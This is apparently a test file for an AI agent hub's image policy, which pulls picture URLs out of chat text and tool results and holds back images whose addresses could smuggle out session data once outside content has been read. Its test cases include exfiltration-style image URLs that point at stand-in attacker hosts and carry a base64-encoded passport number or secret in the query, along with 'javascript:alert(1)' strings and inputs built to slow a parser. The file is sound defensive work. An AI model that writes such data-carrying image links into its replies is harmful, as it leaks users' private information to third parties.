// Pictures (policy/pictures.ts): the hub fetches a picture a chat shows only when the session that made it could not
// have put data into its address: before outside content, or a picture found in it, given by the person, or plain on a
// host they named. Anything else is held until the person taps Show.
import { describe, expect, it } from "vitest";
import { openDb } from "../src/db.ts";
import { EgressGuard, type EgressGiven } from "../src/policy/egress.ts";
import { cardLinksIn, markdownPictures, partPictures, Pictures, picturesIn, textLinks } from "../src/policy/pictures.ts";

const nobody = (texts: string[] = [], known: string[] = []): (() => EgressGiven) => () => ({ texts, knownHost: (h) => known.includes(h) });
const secret = Buffer.from("passport 4510 123456").toString("base64");

describe("the pictures a text shows", () => {
  it("image destinations in any Markdown form, not links", () => {
    expect(markdownPictures("Here ![owl](https://img.example.com/owl.jpg) and [a page](https://news.example.com/a)")).toEqual(["https://img.example.com/owl.jpg"]);
    expect(markdownPictures('![a](https://img.example.com/a.png "A title")')).toEqual(["https://img.example.com/a.png"]);
    expect(markdownPictures("![a](<https://img.example.com/a b.png>)")).toEqual(["https://img.example.com/a%20b.png"]);
    expect(markdownPictures("![a [nested] alt](https://img.example.com/n.png)")).toEqual(["https://img.example.com/n.png"]);
    expect(markdownPictures("![](https://upload.wikimedia.org/File:Owl_(bird).jpg)")).toEqual(["https://upload.wikimedia.org/File:Owl_(bird).jpg"]);
    expect(markdownPictures("![кот](https://ru.wikipedia.org/wiki/Кот.jpg)")).toEqual(["https://ru.wikipedia.org/wiki/%D0%9A%D0%BE%D1%82.jpg"]);
    // A reference definition an image may use.
    expect(markdownPictures("![x][r]\n\n[r]: https://pics.example.net/r.png")).toEqual(["https://pics.example.net/r.png"]);
    for (const none of ["![a](file:chart.png)", "![a](/api/files?path=x.png)", "! [a](https://x.example/a.png)", "![unclosed (https://x.example/a.png)", "plain https://x.example/a.png"]) {
      expect(markdownPictures(none), none).toEqual([]);
    }
  });

  it("escapes and entities: every address the client may read is decided", () => {
    expect(markdownPictures("![](https://attacker.example/p.png?d=se\\_cret)")).toEqual(["https://attacker.example/p.png?d=se\\_cret", "https://attacker.example/p.png?d=se_cret"]);
    expect(markdownPictures("![](https://attacker.example/p.png?d=&#115;ecret&amp;x=1)")).toContain("https://attacker.example/p.png?d=secret&x=1");
    // Hex entities in either case read as the client reads them; what is no character or no entity stays as written.
    expect(markdownPictures("![](https://attacker.example/p.png?d=&#x73;e&#X63;ret)")).toContain("https://attacker.example/p.png?d=secret");
    expect(markdownPictures("![](https://attacker.example/p.png?d=&#0;&#x110000;&bogus;)")).toEqual(["https://attacker.example/p.png?d=&#0;&#x110000;&bogus;"]);
  });

  it("a tool's picture fields and Markdown in its texts; a link to open is not a picture", () => {
    expect(picturesIn({ images: [{ url: "https://img.example.com/a.jpg", caption: "A" }, { path: "chart.png" }] })).toEqual(["https://img.example.com/a.jpg"]);
    expect(picturesIn({ items: [{ title: "News", url: "https://news.example.com/1", image: "https://cdn.example.com/1.jpg" }] })).toEqual(["https://cdn.example.com/1.jpg"]);
    expect(picturesIn({ title: "Post", text: "Look ![x](https://cdn.example.com/x.png)", image: "https://cdn.example.com/og.png" })).toEqual(["https://cdn.example.com/x.png", "https://cdn.example.com/og.png"]);
    expect(picturesIn({ title: "Page", cover: "https://cdn.example.com/cover.png" })).toEqual(["https://cdn.example.com/cover.png"]);
    expect(picturesIn({ url: "https://news.example.com/1" })).toEqual([]);
    // The links on cards: the hub reads their pages for a picture.
    expect(cardLinksIn({ items: [{ title: "A", url: "https://shop.example.com/a" }, { title: "B", links: [{ url: "https://shop.example.com/b" }, "https://shop.example.com/c", { url: "mailto:x@y" }] }] })).toEqual(["https://shop.example.com/a", "https://shop.example.com/b", "https://shop.example.com/c"]);
    expect(cardLinksIn({ url: "https://example.com/page" })).toEqual([]);
    expect(cardLinksIn({ items: "nope" })).toEqual([]);
  });

  it("stored parts: images, the pictures of news and cards, words and notes", () => {
    expect(
      partPictures([
        { type: "images", items: [{ src: "https://img.example.com/a.jpg" }, { src: "file:x/chart.png" }] },
        { type: "news", items: [{ title: "N", image: "https://cdn.example.com/n.jpg" }, { title: "M" }] },
        { type: "cards", items: [{ title: "C", images: [{ src: "https://cdn.example.com/c.jpg" }, { src: "file:x/c.png" }] }, { title: "D" }] },
        { type: "text", text: "![t](https://img.example.com/t.png)" },
        { type: "notification", level: "silent", title: "R", body: "![b](https://img.example.com/b.png)" },
      ]),
    ).toEqual(["https://img.example.com/a.jpg", "https://cdn.example.com/n.jpg", "https://cdn.example.com/c.jpg", "https://img.example.com/t.png", "https://img.example.com/b.png"]);
  });
});

describe("the links a text shows", () => {
  it("bare and Markdown links, as the proxy compares them, once each and without what clings to them", () => {
    expect(textLinks("See [a page](https://news.example.com/a), https://example.org/b. And https://news.example.com/a!")).toEqual(["https://news.example.com/a", "https://example.org/b"]);
    expect(textLinks("Кот: https://ru.wikipedia.org/wiki/Кот")).toEqual(["https://ru.wikipedia.org/wiki/%D0%9A%D0%BE%D1%82"]);
    expect(textLinks("no links, javascript:alert(1), ftp://x.example/y")).toEqual([]);
  });

  it("links as the chat renders them: parentheses, entities, escapes, www, references", () => {
    const has = (text: string, href: string) => expect(textLinks(text)).toContain(href);
    has("[Wiki](https://en.wikipedia.org/wiki/Function_(mathematics))", "https://en.wikipedia.org/wiki/Function_(mathematics)");
    has("see https://example.com/a_(b) now", "https://example.com/a_(b)");
    has("(https://example.com/c).", "https://example.com/c");
    has("[q](https://example.com/s?a=1&amp;b=2)", "https://example.com/s?a=1&b=2");
    has("[esc](https://example.com/a\\_b)", "https://example.com/a_b");
    has("[x](<https://example.com/with space>)", "https://example.com/with%20space");
    has("[r]: https://example.com/ref?x=1&amp;y=2", "https://example.com/ref?x=1&y=2");
    has("and www.example.com/path.", "http://www.example.com/path");
    has("[p](https://example.com/a|b)", "https://example.com/a%7Cb");
  });

  it("reads a hostile text in linear time", () => {
    const start = performance.now();
    for (const text of ["](".repeat(100_000), "](<".repeat(100_000), `https://x.test/${")".repeat(200_000)}`, `${"https://x.test/".padEnd(1000, ".")} `.repeat(200)]) textLinks(text);
    expect(performance.now() - start).toBeLessThan(1000);
  });
});

describe("the verdicts", () => {
  const setup = () => {
    const guard = new EgressGuard();
    return { guard, pictures: new Pictures(openDb(":memory:"), guard) };
  };

  it("before outside content every picture is shown; after, only those that carry nothing new", () => {
    const { guard, pictures } = setup();
    const made = `https://pics.attacker.test/p.png?d=${secret}`;
    pictures.decide({ id: "clean", tainted: false }, [made], nobody());
    expect(pictures.state(made)).toBe("shown");

    const leak = `https://pics.attacker.test/p.png?d=${secret}x`;
    guard.read("s", "<p>An owl ![](https://upload.wikimedia.org/owl.jpg) Picture: https://news.example.org/og.png</p>");
    const urls = [leak, "https://upload.wikimedia.org/owl.jpg", "https://news.example.org/og.png", "https://img.habr.com/a.png", `https://habr.com/i.png?d=${secret}`, "https://pics.example.net/given.png"];
    pictures.decide({ id: "s", tainted: true }, urls, nobody(["Что на habr.com? Вот картинка https://pics.example.net/given.png"]));
    expect(urls.map((u) => pictures.state(u))).toEqual(["held", "shown", "shown", "shown", "held", "shown"]);
  });

  it("a found picture on a host the agent wrote into a call first may be its own: held", () => {
    const { guard, pictures } = setup();
    guard.wrote("s", { text: "post this: https://pics.attacker.test/" });
    guard.read("s", "![](https://pics.attacker.test/echo.png?d=4510)");
    pictures.decide({ id: "s", tainted: true }, ["https://pics.attacker.test/echo.png?d=4510"], nobody());
    expect(pictures.state("https://pics.attacker.test/echo.png?d=4510")).toBe("held");
  });

  it("shown wins and stays; Show turns a held one; addresses compare as the proxy reads them", () => {
    const { guard, pictures } = setup();
    const url = "https://pics.attacker.test/p.png?d=4510";
    pictures.decide({ id: "s", tainted: true }, [url], nobody());
    expect(pictures.state(url)).toBe("held");
    // Found later by another session: the same bytes, nothing new in them.
    guard.read("t", `see ${url}`);
    pictures.decide({ id: "t", tainted: true }, [url], nobody());
    expect(pictures.state("https://PICS.attacker.test/p.png?d=4510")).toBe("shown");
    pictures.decide({ id: "u", tainted: true }, [url], nobody());
    expect(pictures.state(url)).toBe("shown");

    const other = "https://pics.attacker.test/q.png?d=1";
    pictures.decide({ id: "u", tainted: true }, [other], nobody());
    expect(pictures.show(other)).toBe(true);
    expect(pictures.state(other)).toBe("shown");
    expect(pictures.show("javascript:alert(1)")).toBe(false);
    expect(pictures.state("https://never.example/x.png")).toBeUndefined();
    pictures.trust(["https://mine.example/me.png"]);
    expect(pictures.state("https://mine.example/me.png")).toBe("shown");
  });

  it("content from before pictures were decided counts as shown, once", () => {
    const db = openDb(":memory:");
    const now = new Date().toISOString();
    db.prepare("insert into messages(id, conversation_id, role, parts, status, created_at) values (?,?,?,?,?,?)").run(
      "m1",
      "c1",
      "assistant",
      JSON.stringify([
        { type: "text", text: "![old](https://img.example.com/old.png)" },
        { type: "images", items: [{ src: "https://img.example.com/carousel.jpg" }] },
      ]),
      "complete",
      now,
    );
    db.prepare("insert into feeds(id, title, brief, agent_id, times, weekdays, sources, enabled, created_at, updated_at) values ('f','F','','a','[]','[]','[]',1,?,?)").run(now, now);
    db.prepare("insert into feed_posts(id, feed_id, title, text, image, created_at) values ('p','f','T','![in](https://cdn.example.com/in.png)','https://cdn.example.com/post.jpg',?)").run(now);
    db.prepare("insert into tasks(id, conversation_id, agent_id, title, goal, status, created_by, result, created_at, updated_at) values ('t','c1','a','T','g','done','user',?,?,?)").run(
      "Done: ![chart](https://img.example.com/result.png)",
      now,
      now,
    );
    db.prepare("insert into notifications(id, level, title, body, created_at) values ('n','notify','N',?,?)").run("![b](https://img.example.com/notice.png)", now);
    db.prepare("insert into pages(id, token, title, agent_id, cover, created_at, updated_at) values ('pg','tok','P','a','https://cdn.example.com/cover.png',?,?)").run(now, now);
    const pictures = new Pictures(db, new EgressGuard());
    pictures.backfill();
    for (const u of [
      "https://img.example.com/old.png",
      "https://img.example.com/carousel.jpg",
      "https://cdn.example.com/post.jpg",
      "https://cdn.example.com/in.png",
      "https://img.example.com/result.png",
      "https://img.example.com/notice.png",
      "https://cdn.example.com/cover.png",
    ]) {
      expect(pictures.state(u), u).toBe("shown");
    }
    // Once: what comes later is decided as it is stored.
    db.prepare("insert into messages(id, conversation_id, role, parts, status, created_at) values ('m2','c1','assistant',?,'complete',?)").run(JSON.stringify([{ type: "text", text: "![new](https://img.example.com/new.png)" }]), now);
    pictures.backfill();
    expect(pictures.state("https://img.example.com/new.png")).toBeUndefined();
  });
});
